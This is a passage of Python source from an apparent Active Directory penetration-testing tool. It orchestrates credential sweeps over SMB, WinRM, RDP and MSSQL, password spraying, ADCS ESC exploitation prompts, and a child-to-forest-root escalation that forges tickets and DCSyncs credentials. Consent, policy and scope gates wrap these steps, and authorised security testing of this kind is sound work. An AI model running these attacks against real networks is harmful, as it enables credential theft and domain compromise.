    This extracts the logic from the shell wrapper so orchestration
    can live outside ``adscan.py``.
    """
    if not args:
        print_error("You must specify a domain. Usage: enum_all_privs <domain>")
        return

    domain = args.strip()

    # Verify that the domain exists in domains_data
    if domain not in shell.domains_data:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(f"The domain {marked_domain} is not in the database.")
        return

    marked_domain = mark_sensitive(domain, "domain")
    print_success(
        f"Enumerating post-auth access for all users in domain {marked_domain}"
    )

    # Check if credentials are stored
    if (
        "credentials" not in shell.domains_data[domain]
        or not shell.domains_data[domain]["credentials"]
    ):
        marked_domain = mark_sensitive(domain, "domain")
        print_error(f"No credentials stored for domain {marked_domain}")
        return

    auto = _prompt_events.ask_as("privileges.run_enum_all_user_postauth_access.perform_automatic_enumeration", Confirm.ask)("Do you want to perform automatic enumeration", default=False)

    # Iterate over each user and their credentials
    for username, credential in shell.domains_data[domain]["credentials"].items():
        # Check if the credential is a hash or a password
        if shell.is_hash(credential):
            marked_username = mark_sensitive(username, "user")
            print_error(
                f"Skipping user {marked_username} - has a hash instead of a password"
            )
            continue

        # Call ask_for_user_privs for each user
        if not auto:
            auto = _prompt_events.ask_as("privileges.run_enum_all_user_postauth_access.switch_automatic_enumeration", Confirm.ask)(
                "Do you want to switch to automatic enumeration", default=False
            )
        shell.ask_for_user_privs(domain, username, credential, auto)


def run_enum_all_user_privs(shell: Any, args: str | None) -> None:
    """Backward-compatible alias for all-user post-auth access enumeration."""
    run_enum_all_user_postauth_access(shell, args)


def run_user_postauth_access(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    hosts: list[str] | None = None,
) -> None:
    """Enumerate post-auth service access for a user across multiple services."""
    if domain not in shell.domains_data:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(f"Domain {marked_domain} not found.")
        return

    from adscan_internal.services.scan_phases import (  # noqa: PLC0415
        NEW_CREDENTIAL_HOST_ACCESS_CHECK_ID,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        check_consented,
    )

    marked_username = mark_sensitive(username, "user")
    marked_domain = mark_sensitive(domain, "domain")
    # Consent seam of module:new_credential.host_access: off -> nothing asked,
    # nothing sent; the default is yes only under a policy that turns it on.
    if not check_consented(
        shell,
        NEW_CREDENTIAL_HOST_ACCESS_CHECK_ID,
        prompt=(
            "Do you want to enumerate host/service access for user "
            f"{marked_username} on various services on hosts? "
            f"(⚠ WARNING: This will saturate the network if the number of hosts in domain {marked_domain} is very high)"
        ),
    ):
        return

    run_service_access_sweep(
        shell,
        domain=domain,
        username=username,
        password=password,
        services=["smb", "winrm", "rdp", "mssql"],
        hosts=hosts,
        prompt=True,
        scope_preference="optimized",
    )


def run_postauth_service_and_share_followup(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    hosts: list[str] | None = None,
    prompt: bool = False,
    scope_preference: str = "optimized",
) -> None:
    """Run the standard post-auth follow-up for one user.

    This is the shared "minimal valuable" post-auth workflow reused by attack-step
    follow-ups and post-pivot follow-ups:

    1. Probe service access across SMB/WinRM/RDP/MSSQL
       (``module:new_credential.host_access``, gated in ``run_service_access_sweep``).
    2. Enumerate authenticated SMB shares reachable by that user
       (``module:new_credential.share_access``, which also needs the share
       collection ``module:domain_collection.shares``).
    """
    from adscan_internal.cli.smb_shares_view import SharesViewMode, run_native_shares_view
    from adscan_internal.services.scan_phases import (  # noqa: PLC0415
        NEW_CREDENTIAL_SHARE_ACCESS_CHECK_ID,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
    )

    run_service_access_sweep(
        shell,
        domain=domain,
        username=username,
        password=password,
        services=["smb", "winrm", "rdp", "mssql"],
        hosts=hosts,
        prompt=prompt,
        scope_preference=scope_preference,
    )
    if not gate_check_runner(shell, NEW_CREDENTIAL_SHARE_ACCESS_CHECK_ID):
        return
    # The live share view below connects to the domain's PDC (no host named).
    from adscan_internal.cli.smb import pdc_share_host_in_scope  # noqa: PLC0415

    if not pdc_share_host_in_scope(
        shell, domain, surface="smb_share_enumeration", what="SMB share enumeration"
    ):
        return
    run_native_shares_view(
        shell,
        domain=domain,
        mode=SharesViewMode.LIVE,
        username=username,
        credential=password,
    )


def run_service_access_sweep(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    services: list[str],
    hosts: list[str] | None = None,
    prompt: bool = False,
    scope_preference: str = "optimized",
    include_previously_tested: bool = False,
    workflow_intent: str | None = None,
) -> None:
    """Enumerate access across a set of services for one user.

    The execution seam of ``module:new_credential.host_access``: when the active
    policy switches it off, nothing is sent and the refusal is explained once.
    Every caller (the post-auth access check, the "Check New Host Access"
    follow-up, the post-pivot and pivot-capable access probes, ESC13) converges
    here. The SQL Server leg is also the action of
    ``module:domain_collection.mssql`` and is skipped when that check is off.
    """
    from adscan_internal.services.scan_phases import (  # noqa: PLC0415
        NEW_CREDENTIAL_HOST_ACCESS_CHECK_ID,
        NEW_CREDENTIAL_HOST_ACCESS_SERVICE_OWNERS,
    )
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_check_runner,
    )

    if not gate_check_runner(shell, NEW_CREDENTIAL_HOST_ACCESS_CHECK_ID):
        return
    if domain not in shell.domains_data:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(f"Domain {marked_domain} not found.")
        return

    for service in services:
        owner_check = NEW_CREDENTIAL_HOST_ACCESS_SERVICE_OWNERS.get(
            str(service or "").strip().lower(), ""
        )
        if owner_check and not gate_check_runner(shell, owner_check):
            continue
        try:
            workspace_cwd = resolve_workspace_cwd(shell)
            domains_dir = getattr(shell, "domains_dir", "domains")

            cleaned_hosts = [
                h.strip() for h in (hosts or []) if isinstance(h, str) and h.strip()
            ]
            current_scope_preference = scope_preference
            if not cleaned_hosts and current_scope_preference == "optimized":
                current_scope_preference = resolve_domain_service_scope_preference(
                    shell,
                    workspace_dir=workspace_cwd,
                    domains_dir=domains_dir,
                    domain=domain,
                    service=service,
                    domain_data=shell.domains_data.get(domain, {}),
                    prompt_title=(
                        f"Choose the target scope for {service.upper()} post-auth service sweeps:"
                    ),
                )
            while True:
                targets: str | None = None
                original_targets_arg: str | None = None
                current_target_entries: set[str] = set()
                source = "explicit_hosts"
                if cleaned_hosts:
                    current_target_list = list(dict.fromkeys(cleaned_hosts))
                    current_target_entries = {
                        entry.lower() for entry in current_target_list
                    }
                    original_targets_arg = _build_service_sweep_target_argument(
                        workspace_dir=workspace_cwd,
                        domains_dir=domains_dir,
                        domain=domain,
                        service=service,
                        username=username,
                        targets=current_target_list,
                    )
                    targets = original_targets_arg
                else:
                    default_hosts_file, source = resolve_domain_service_target_file(
                        workspace_cwd,
                        domains_dir,
                        domain,
                        service=service,
                        domain_data=shell.domains_data.get(domain, {}),
                        scope_preference=current_scope_preference,
                    )
                    if not default_hosts_file:
                        if source.endswith("_no_open_hosts_current_vantage"):
                            print_info(
                                f"{service.upper()} sweep skipped: no "
                                f"{service.upper()}-open hosts were found in the "
                                "current-vantage port inventory."
                            )
                            print_info_debug(
                                "[privileges] skipping service sweep because "
                                f"source={source} domain={mark_sensitive(domain, 'domain')} "
                                f"service={service}"
                            )
                        break
                    targets = default_hosts_file
                    target_count = count_target_file_entries(default_hosts_file)
                    print_info_debug(
                        f"[privileges] using domain target file source={source} "
                        f"for {mark_sensitive(domain, 'domain')}: "
                        f"{mark_sensitive(str(targets), 'path')}"
                    )
                    print_info(
                        f"{service.upper()} sweep scope: "
                        f"{mark_sensitive(source, 'detail')} "
                        f"({target_count} target(s))"
                    )
                    targeting_notice = consume_service_targeting_fallback_notice(
                        shell,
                        workspace_dir=workspace_cwd,
                        domains_dir=domains_dir,
                        domain=domain,
                        service=service,
                        source=source,
                    )
                    if targeting_notice:
                        print_info(targeting_notice)
                    current_target_entries = load_target_entries(default_hosts_file)
                    current_target_list = sorted(current_target_entries)
                    original_targets_arg = default_hosts_file

                effective_target_list = _select_effective_service_targets(
                    shell,
                    workspace_dir=workspace_cwd,
                    domains_dir=domains_dir,
                    domain=domain,
                    username=username,
                    service=service,
                    current_targets=current_target_list,
                    include_previously_tested=include_previously_tested,
                )
                effective_target_entries = {
                    entry.lower() for entry in effective_target_list
                }
                if (
                    effective_target_list == current_target_list
                    and original_targets_arg
                ):
                    targets = original_targets_arg
                else:
                    targets = _build_service_sweep_target_argument(
                        workspace_dir=workspace_cwd,
                        domains_dir=domains_dir,
                        domain=domain,
                        service=service,
                        username=username,
                        targets=effective_target_list,
                    )
                if not targets:
                    found_hosts = False
                    if cleaned_hosts:
                        break
                    next_scope_preference = _resolve_next_broader_scope(
                        service=service,
                        source=source,
                        current_scope_preference=current_scope_preference,
                    )
                    if not next_scope_preference:
                        break
                    next_targets_file, _next_source = (
                        resolve_domain_service_target_file(
                            workspace_cwd,
                            domains_dir,
                            domain,
                            service=service,
                            domain_data=shell.domains_data.get(domain, {}),
                            scope_preference=next_scope_preference,
                        )
                    )
                    next_target_count = count_target_file_entries(next_targets_file)
                    if not next_targets_file or next_target_count <= 0:
                        break
                    next_target_entries = load_target_entries(next_targets_file)
                    if next_target_entries and next_target_entries.issubset(
                        current_target_entries
                    ):
                        print_info_debug(
                            "[privileges] skipping broader sweep prompt because "
                            f"{mark_sensitive(next_scope_preference, 'detail')} does not add "
                            f"new {service.upper()} targets beyond "
                            f"{mark_sensitive(source, 'detail')}"
                        )
                        break
                    if not _prompt_broader_postauth_scope_retry(
                        shell,
                        service=service,
                        domain=domain,
                        current_source=source,
                        next_scope_preference=next_scope_preference,
                        next_target_count=next_target_count,
                    ):
                        break
                    current_scope_preference = next_scope_preference
                    continue

                marked_domain = mark_sensitive(domain, "domain")
                marked_username = mark_sensitive(username, "user")
                print_info(
                    f"Starting {service} privilege enumeration for user {marked_username}"
                )
                sweep_coverage = SweepCoverage()
                if service == "rdp":
                    print_info_debug(
                        "[privileges] service access sweep dispatch: "
                        f"domain={marked_domain} user={marked_username} service={service} "
                        f"backend=aardwolf prompt_on_success={prompt!r} "
                        f"targets={mark_sensitive(str(targets), 'path')}"
                    )
                    found_hosts = bool(
                        run_rdp_service_access_sweep(
                            shell,
                            domain=domain,
                            username=username,
                            password=password,
                            targets=str(targets),
                            prompt=prompt,
                            target_count=(
                                len(cleaned_hosts)
                                if cleaned_hosts
                                else len(effective_target_list)
                            ),
                            coverage=sweep_coverage,
                        )
                    )
                elif service == "winrm":
                    winrm_psrp_reason = _resolve_winrm_psrp_backend_reason(
                        shell,
                        domain=domain,
                        username=username,
                        password=password,
                    )
                    print_info(
                        "Using PSRP backend for WINRM access checks "
                        f"({mark_sensitive(winrm_psrp_reason, 'detail')})."
                    )
                    print_info_debug(
                        "[privileges] service access sweep dispatch: "
                        f"domain={marked_domain} user={marked_username} service={service} "
                        f"backend={WINRM_ACCESS_PROBE_BACKEND} reason={winrm_psrp_reason} "
                        f"prompt_on_success={prompt!r} "
                        f"targets={mark_sensitive(str(targets), 'path')}"
                    )
                    found_hosts = _run_winrm_psrp_service_access_sweep(
                        shell,
                        workspace_dir=workspace_cwd,
                        domains_dir=domains_dir,
                        domain=domain,
                        username=username,
                        password=password,
                        targets=effective_target_list,
                        prompt=prompt,
                        workflow_intent=workflow_intent,
                        coverage=sweep_coverage,
                    )
                elif service == "smb":
                    print_info(
                        "Using native aiosmb backend for SMB access checks."
                    )
                    print_info_debug(
                        "[privileges] service access sweep dispatch: "
                        f"domain={marked_domain} user={marked_username} service={service} "
                        f"backend={SMB_ACCESS_PROBE_BACKEND} "
                        f"prompt_on_success={prompt!r} "
                        f"targets={mark_sensitive(str(targets), 'path')}"
                    )
                    found_hosts = _run_native_smb_service_access_sweep(
                        shell,
                        workspace_dir=workspace_cwd,
                        domains_dir=domains_dir,
                        domain=domain,
                        username=username,
                        password=password,
                        targets=effective_target_list,
                        prompt=prompt,
                        coverage=sweep_coverage,
                    )
                elif service == "mssql":
                    print_info(
                        "Using native impacket TDS backend for MSSQL access checks."
                    )
                    print_info_debug(
                        "[privileges] service access sweep dispatch: "
                        f"domain={marked_domain} user={marked_username} service={service} "
                        f"backend={MSSQL_ACCESS_PROBE_BACKEND} "
                        f"prompt_on_success={prompt!r} "
                        f"targets={mark_sensitive(str(targets), 'path')}"
                    )
                    found_hosts = _run_native_mssql_service_access_sweep(
                        shell,
                        workspace_dir=workspace_cwd,
                        domains_dir=domains_dir,
                        domain=domain,
                        username=username,
                        password=password,
                        targets=effective_target_list,
                        prompt=prompt,
                        coverage=sweep_coverage,
                    )
                else:
                    # Every service ADscan sweeps (smb, winrm, rdp, mssql) has a
                    # native backend handled above; there is no subprocess
                    # fallback. An unknown service value is a caller bug — skip
                    # it defensively instead of shelling out.
                    print_info_debug(
                        "[privileges] service access sweep dispatch: "
                        f"domain={marked_domain} user={marked_username} service={service} "
                        f"backend=none (no native probe for this service) "
                        f"prompt_on_success={prompt!r} "
                        f"targets={mark_sensitive(str(targets), 'path')}"
                    )
                    print_warning(
                        f"No native access-check backend for service '{service}'; skipping."
                    )
                    found_hosts = False
                if sweep_coverage.stopped:
                    # The operator stopped this sweep: never widen its scope.
                    # A skipped phase or a stopped scan or command also ends the
                    # remaining services (their sweeps belong to the same stop).
                    if _sweep_stop_ends_services():
                        return
                    break
                if found_hosts or cleaned_hosts:
                    break

                next_scope_preference = _resolve_next_broader_scope(
                    service=service,
                    source=source,
                    current_scope_preference=current_scope_preference,
                )
                if not next_scope_preference:
                    break
                next_targets_file, _next_source = resolve_domain_service_target_file(
                    workspace_cwd,
                    domains_dir,
                    domain,
                    service=service,
                    domain_data=shell.domains_data.get(domain, {}),
                    scope_preference=next_scope_preference,
                )
                next_target_count = count_target_file_entries(next_targets_file)
                if not next_targets_file or next_target_count <= 0:
                    break
                next_target_entries = load_target_entries(next_targets_file)
                if next_target_entries and next_target_entries.issubset(
                    effective_target_entries or current_target_entries
                ):
                    print_info_debug(
                        "[privileges] skipping broader sweep prompt because "
                        f"{mark_sensitive(next_scope_preference, 'detail')} does not add "
                        f"new {service.upper()} targets beyond "
                        f"{mark_sensitive(source, 'detail')}"
                    )
                    break
                if not _prompt_broader_postauth_scope_retry(
                    shell,
                    service=service,
                    domain=domain,
                    current_source=source,
                    next_scope_preference=next_scope_preference,
                    next_target_count=next_target_count,
                ):
                    break
                current_scope_preference = next_scope_preference
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_error(f"Error processing service {service}.")
            print_exception(show_locals=False, exception=exc)


def _sweep_stop_ends_services() -> bool:
    """Whether the stop that ended a sweep also ends the remaining services."""
    control = scan_control()
    return bool(control.abort_requested() or control.phase_skip_active())


_NEW_CREDENTIAL_PASSWORD_REUSE = "module:new_credential.password_reuse"


def _owned_password_reuse_consented(shell: Any, *, prompt: str) -> bool:
    """Decide whether to spray an obtained account's own password.

    The spray is the owned-credential reuse of ``module:password_spraying.reuse``;
    offering it for each obtained account is ``module:new_credential.password_reuse``,
    which requires the reuse check, so the trigger runs only when BOTH are on.
    Off: nothing is asked and nothing is sent (refusal explained once). The
    question defaults to yes only under a scan policy in force.
    """
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        check_consented,
    )

    return check_consented(shell, _NEW_CREDENTIAL_PASSWORD_REUSE, prompt=prompt, surface="spray")


#: Every network action ``run_user_postauth_access_with_orchestration`` can start
#: for an account, mapped to the scan-policy check that gates it, or to the
#: reason it is not a separate check. Locked by
#: ``tests/unit/scan_policy/test_network_actions_are_checks.py``: a new call in
#: that function must be classified here.
POSTAUTH_ORCHESTRATION_ACTIONS: dict[str, str] = {
    "run_user_postauth_access": "module:new_credential.host_access",
    "ask_for_enum_shares": "module:new_credential.share_access",
    "spraying_with_password": "module:new_credential.password_reuse",
    "run_enum_adcs_privs": (
        "not a check: reads the ADCS inventory already collected; each ESC it then "
        "offers is gated by its own technique check"
    ),
    "ask_for_enumerate_user_aces": (
        "not a check: reads ACLs from the attack graph already collected; only the "
        "REPL command and an explicit include_acl_enumeration reach it"
    ),
}


def run_user_postauth_access_with_orchestration(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
    hosts: list[str] | None = None,
    include_acl_enumeration: bool = True,
) -> None:
    """Enumerate post-auth user opportunities after attack-path review.

    This flow focuses on service access, delegations, ADCS, shares, and
    spraying. Low-priv ACL review is intentionally optional and can be skipped
    by callers such as ``ask_for_user_privs`` because attack paths already
    surface those routes earlier in the UX.
    """
    from rich.prompt import Confirm

    # First, run the basic privilege enumeration
    run_user_postauth_access(
        shell, domain=domain, username=username, password=password, hosts=hosts
    )

    # Additional orchestration after privilege enumeration
    if include_acl_enumeration:
        shell.ask_for_enumerate_user_aces(domain, username, password)

    # Check if the user has Kerberos delegations in the attack graph.
    # Data is persisted by the native LDAP collector (allowedtodelegate +
    # hasunconstrainedauth on the user's node). No subprocess re-enum.
    try:
        from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
            get_node_by_label,
        )

        _node = get_node_by_label(
            shell, domain, label=f"{username.upper()}@{domain.upper()}"
        )
        _props = (_node or {}).get("properties", {}) if _node else {}
        _constrained_spns: list = list(_props.get("allowedtodelegate") or [])
        _unconstrained: bool = bool(_props.get("hasunconstrainedauth"))
        if _constrained_spns or _unconstrained:
            marked_username = mark_sensitive(username, "user")
            if _constrained_spns:
                print_info(
                    f"User {marked_username} has constrained delegation "
                    f"configured for: {', '.join(_constrained_spns)}"
                )
            if _unconstrained:
                print_warning(
                    f"User {marked_username} has unconstrained delegation — "
                    "high-value target for ticket harvesting."
                )
    except Exception as _exc:  # noqa: BLE001
        telemetry.capture_exception(_exc)
        print_exception(exception=_exc)

    # Check if there is ADCS in the domain
    if shell.domains_data[domain].get("adcs"):
        marked_username = mark_sensitive(username, "user")
        respuesta_adcs = _prompt_events.ask_as("privileges.run_user_postauth_access_with_orchestration", Confirm.ask)(
            f"Do you want to enumerate ADCS privileges for user {marked_username}?"
        )
        if respuesta_adcs:
            run_enum_adcs_privs(
                shell, domain=domain, username=username, password=password
            )

    _objective_reached = policy_settings.domain_compromise_reached(shell, domain)
    if not _objective_reached:
        shell.ask_for_enum_shares(domain, username, password)
    if not shell.is_hash(password):
        # The account's own password, compared offline with the other
        # credentials already held (password reuse). Nothing is sent, so it
        # runs whatever the objective or the answer below.
        try:
            from adscan_internal.cli.spraying import check_candidates_offline  # noqa: PLC0415

            check_candidates_offline(shell, domain, [password])
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
    if not _objective_reached:
        if shell.is_hash(password):
            marked_username = mark_sensitive(username, "user")
            marked_domain = mark_sensitive(domain, "domain")
            print_info_verbose(
                "Skipping password spraying prompt for user "
                f"{marked_username} in domain {marked_domain} because the "
                "credential is a hash."
            )
        else:
            marked_password = mark_sensitive(password, "password")
            marked_username = mark_sensitive(username, "user")
            marked_domain = mark_sensitive(domain, "domain")
            if _owned_password_reuse_consented(
                shell,
                prompt=(
                    "Do you want to perform a password spraying with the "
                    f"{marked_password} password of the user {marked_username} "
                    f"in the {marked_domain} domain?"
                ),
            ):
                shell.spraying_with_password(
                    domain, password, check_id=_NEW_CREDENTIAL_PASSWORD_REUSE
                )
    marked_username = mark_sensitive(username, "user")
    print_success(f"Complete enumeration for user {marked_username}")


def run_enum_adcs_privs(
    shell: Any, *, domain: str, username: str, password: str
) -> None:
    """Enumerate ADCS privileges for a user and prompt for exploitation."""
    from adscan_internal.cli.adcs import ask_for_adcs_esc

    try:
        pdc_ip = shell.domains_data[domain].get("pdc")
        if not pdc_ip:
            marked_domain = mark_sensitive(domain, "domain")
            print_error(
                f"Missing PDC IP for domain {marked_domain}. "
                "Re-run domain initialization or update domain data."
            )
            return

        marked_username = mark_sensitive(username, "user")
        marked_domain = mark_sensitive(domain, "domain")
        print_info(
            f"Enumerating ADCS privileges for user {marked_username} in domain {marked_domain}"
        )

        domain_dir = shell.domains_data[domain].get("dir")
        vulnerabilities = None

        # Try native collector inventory first (Phase 1 already ran).
        if isinstance(domain_dir, str) and domain_dir:
            try:
                from adscan_internal.services.attack_graph_service import (
                    _attack_path_get_recursive_groups,
                    resolve_adcs_vulns_from_inventory,
                )

                groups = _attack_path_get_recursive_groups(
                    shell, domain=domain, samaccountname=username
                )
                vulnerabilities = resolve_adcs_vulns_from_inventory(
                    domain_dir, username=username, groups=groups
                )
                if vulnerabilities is not None:
                    print_info_verbose(
                        f"[ADCS] Loaded {len(vulnerabilities)} finding(s) from native collector inventory."
                    )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
                vulnerabilities = None

        if vulnerabilities is None:
            print_info(
                "No ADCS inventory found for this domain. "
                "Run a full scan to populate the ADCS inventory."
            )
            return

        # Process vulnerabilities
        ca_vulns = [v for v in vulnerabilities if v.source == "ca"]
        template_vulns = [v for v in vulnerabilities if v.source == "template"]

        if ca_vulns:
            marked_username = mark_sensitive(username, "user")
            print_warning(
                f"Vulnerabilities in Certificate Authorities for user {marked_username}:"
            )
            for vuln in sorted(ca_vulns, key=lambda v: int(v.esc_number)):
                shell.console.print(f"   - ESC{vuln.esc_number}")
                ask_for_adcs_esc(
                    shell,
                    domain=domain,
                    esc=vuln.esc_number,
                    username=username,
                    password=password,
                    template=None,
                )
        else:
            marked_username = mark_sensitive(username, "user")
            print_error(
                f"No vulnerabilities found in Certificate Authorities for user {marked_username}"
            )

        if template_vulns:
            for vuln in template_vulns:
                print_warning(
                    f"Vulnerability in template '{vuln.template}': ESC{vuln.esc_number}"
                )
                ask_for_adcs_esc(
                    shell,
                    domain=domain,
                    esc=vuln.esc_number,
                    username=username,
                    password=password,
                    template=vuln.template,
                )
        elif not ca_vulns:
            print_error("No vulnerabilities found in Certificate Templates.")

    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error enumerating ADCS.")
        print_exception(show_locals=False, exception=e)


def run_raise_child(shell: Any, *, domain: str, username: str, password: str) -> Any:
    """Escalate from a child domain to the forest root using the native skelsec stack.

    Uses ``raise_child_native`` (kerbad + aiosmb DRSUAPI + native ticket forging).
    No subprocess, no impacket dependency at runtime.  Survives NTLM-disabled,
    AES-only, and signing-required environments.

    Returns the ``RaiseChildNativeOutcome`` on completion (whether success or a
    handled failure) so callers that need a reliable success/failure signal — the
    attack-path execution dispatch — can read ``outcome.success`` without
    duplicating any of the credential-surfacing / credential-store logic below.
    Returns ``None`` only on an early prerequisite failure (domain not
    initialized, no parent, missing PDC IP) or an unexpected exception. Existing
    interactive callers ignore the return value.
    """
    from adscan_internal.services.exploitation import ExploitationService

    try:
        if domain not in shell.domains_data:
            marked_domain = mark_sensitive(domain, "domain")
            print_error(f"Domain {marked_domain} is not initialized in this session.")
            return None

        parts = domain.split(".", 1)
        if len(parts) < 2 or parts[1] not in shell.domains_data:
            marked_domain = mark_sensitive(domain, "domain")
            print_error(
                f"Cannot identify a parent domain for {marked_domain}. "
                "raise_child requires the parent (forest root) domain to be initialized first."
            )
            return None

        parent_domain = parts[1]
        # Engagement scope is contractual: the forest root is acted on only when
        # it is in scope, whoever asks (an attack-path step, the post-compromise
        # drain or a manual command).
        from adscan_internal.services.engagement_scope import (  # noqa: PLC0415
            gate_cross_domain_technique,
        )

        if not gate_cross_domain_technique(
            shell,
            technique="RaiseChild",
            source_domain=domain,
            target_domain=parent_domain,
            surface="raise_child",
        ):
            return None
        # krbtgt cannot sign in (disabled by design); the escalation needs a
        # real child-domain administrator to mint the TGT it re-signs.
        from adscan_internal.services.cross_domain_escalation import (  # noqa: PLC0415
            is_signin_principal,
        )

        if not is_signin_principal(username):
            print_warning(
                "RaiseChild needs a child-domain administrator that can sign in; "
                f"{mark_sensitive(username, 'user')} cannot authenticate."
            )
            return None
        child_dc_ip = shell.domains_data[domain].get("pdc")
        parent_dc_ip = shell.domains_data[parent_domain].get("pdc")
        if not child_dc_ip or not parent_dc_ip:
            print_error(
                "Missing PDC IP for child or parent domain. "
                "Re-run domain initialization."
            )
            return None

        child_dc_hostname = shell.domains_data[domain].get("pdc_hostname")
        parent_dc_hostname = shell.domains_data[parent_domain].get("pdc_hostname")

        # Decide credential shape: NT hash if password is hash-shaped, else password.
        password_arg: str | None = password
        nt_hash_arg: str | None = None
        try:
            if shell.is_hash(password):
                password_arg = None
                nt_hash_arg = password
        except Exception:
            pass

        marked_child = mark_sensitive(domain, "domain")
        marked_parent = mark_sensitive(parent_domain, "domain")
        print_info_verbose(
            f"[raise_child] native escalation: {marked_child} -> {marked_parent}"
        )

        # RaiseChild only fires because the child is already ``auth=pwned`` — its
        # krbtgt was DCSync'd minutes earlier by the compromise that unlocked this
        # escalation. Reuse that already-extracted key so Step 3 does NOT replicate
        # krbtgt a second time (the redundant single-object replicate that
        # intermittently fails with ERROR_DS_DRA_BAD_DN). Read the NT hash from the
        # credential store (``credentials["krbtgt"]`` is the scalar NT-hash secret)
        # and the AES-256 key from the credential-store meta SSOT
        # (``credentials_meta["krbtgt"]["aes256_key"|"aes256"]``). Best-effort: any
        # miss leaves both None and Step 3 falls back to the DCSync path.
        child_krbtgt_nt_hash: str | None = None
        child_krbtgt_aes256: str | None = None
        try:
            child_creds = (shell.domains_data.get(domain, {}) or {}).get("credentials", {}) or {}
            stored_krbtgt = child_creds.get("krbtgt")
            if isinstance(stored_krbtgt, str) and shell.is_hash(stored_krbtgt):
                child_krbtgt_nt_hash = stored_krbtgt.strip() or None
            from adscan_internal.services.credentials.privilege_role import (
                get_credential_meta,
            )

            krbtgt_meta = get_credential_meta(shell, domain=domain, username="krbtgt")
            if isinstance(krbtgt_meta, dict):
                aes_stored = krbtgt_meta.get("aes256_key") or krbtgt_meta.get("aes256")
                if isinstance(aes_stored, str) and aes_stored.strip():
                    child_krbtgt_aes256 = aes_stored.strip()
        except Exception:  # noqa: BLE001
            child_krbtgt_nt_hash = None
            child_krbtgt_aes256 = None

        service = ExploitationService()
        result = service.persistence.raise_child_native(
            child_domain=domain,
            child_dc_ip=child_dc_ip,
            parent_domain=parent_domain,
            parent_dc_ip=parent_dc_ip,
            username=username,
            password=password_arg,
            nt_hash=nt_hash_arg,
            child_dc_hostname=child_dc_hostname,
            parent_dc_hostname=parent_dc_hostname,
            child_krbtgt_nt_hash=child_krbtgt_nt_hash,
            child_krbtgt_aes256=child_krbtgt_aes256,
        )

        if not result.success:
            stage = result.stage_failed or "unknown"
            detail = result.error or "no error detail returned"
            print_error(
                f"raise_child native escalation failed at stage '{stage}': {detail}"
            )
            # Surface partial credentials (e.g. child krbtgt) so the operator can
            # use them downstream even if the parent dump did not complete.
            for cred in result.credentials:
                marked_username = mark_sensitive(cred["username"], "user")
                marked_nt_hash = mark_sensitive(cred["nt_hash"], "password")
                print_warning(
                    f"Partial credential recovered - Domain: {cred['domain']}, "
                    f"User: {marked_username}, NT Hash: {marked_nt_hash}"
                )
                shell.add_credential(cred["domain"], cred["username"], cred["nt_hash"], credential_origin="dcsync")
            return result

        # Success: surface all credentials and the forged ccache path.
        for cred in result.credentials:
            marked_username = mark_sensitive(cred["username"], "user")
            marked_nt_hash = mark_sensitive(cred["nt_hash"], "password")
            print_warning(
                f"Credential found - Domain: {cred['domain']}, "
                f"User: {marked_username}, NT Hash: {marked_nt_hash}"
            )
            shell.add_credential(cred["domain"], cred["username"], cred["nt_hash"], credential_origin="dcsync")

        if result.forged_ticket_path:
            print_info_debug(
                f"[raise_child] inter-realm ccache: {result.forged_ticket_path}"
            )

        # --- Forest-root loot DCSync via the generic DCSync path ---------------
        # The escalation itself is proven: the service obtained a cross-realm
        # ``cifs/<parent_dc>@PARENT`` TGS authenticating us as the SID-history
        # Enterprise Admin (``result.parent_ccache_path``). Now replicate the
        # forest-root credentials through the SAME generic native DCSync every
        # other DCSync uses, so the operator gets the standard target selector
        # (full directory / krbtgt only / a specific admin) instead of the old
        # hardcoded "krbtgt + Administrator only". Routing through
        # ``execute_dcsync_native`` also promotes the parent domain to ``pwned``
        # via the DA-controlled promotion SSOT (a successful DRSUAPI replication
        # of a Tier-0 secret is proof of DA-level control), and persists every
        # replicated credential itself — so we neither double-persist nor lose
        # anything downstream readers of the outcome relied on.
        parent_ccache = result.parent_ccache_path
        if parent_ccache:
            from adscan_internal.cli.kerberos import _resolve_dcsync_target_user
            from adscan_internal.cli.secretsdump import execute_dcsync_native

            # Selector: default "All" (auto-resolved to a full dump in a
            # non-interactive run), "krbtgt" for krbtgt-only, or a specific DA.
            target_user_raw = _resolve_dcsync_target_user(
                shell, domain=parent_domain
            )
            target_user = (target_user_raw or "").strip()
            if not target_user:
                # Operator cancelled the selector — the escalation still
                # succeeded; skip the loot dump and report success.
                print_info(
                    "raise_child: forest-root replication cancelled by operator; "
                    "escalation proven, no secrets replicated."
                )
            else:
                # Same mapping as the interactive DCSync call site
                # (cli/kerberos.py): None means the full NTDS walk.
                target_users_for_native: list[str] | None = (
                    None if target_user.casefold() == "all" else [target_user]
                )
                # Inject the forged parent ccache through the context seam. The
                # ``.ccache`` suffix on the ``password`` field routes it to the
                # explicit-ccache (slot-1) branch of execute_dcsync_native, which
                # is exempt from the principal guard by design (a minted service
                # ticket). ``auth_domain`` stays the CHILD domain so the cross-
                # realm bind follows the referral, mirroring the removed Step 6.
                previous_context = getattr(shell, "_current_dcsync_context", None)
                shell._current_dcsync_context = {
                    "domain": parent_domain,
                    "username": username,
                    "password": parent_ccache,
                    "target_user": target_user,
                    "retry_attempted": False,
                }
                try:
                    execute_dcsync_native(
                        shell,
                        domain=parent_domain,
                        auth_domain=domain,
                        target_users=target_users_for_native,
                    )
                finally:
                    shell._current_dcsync_context = previous_context

        print_success(
            f"Escalation completed. {marked_child} -> forest root "
            f"{marked_parent} (admin: {result.parent_administrator or 'Administrator'})."
        )
        return result

    except Exception as e:
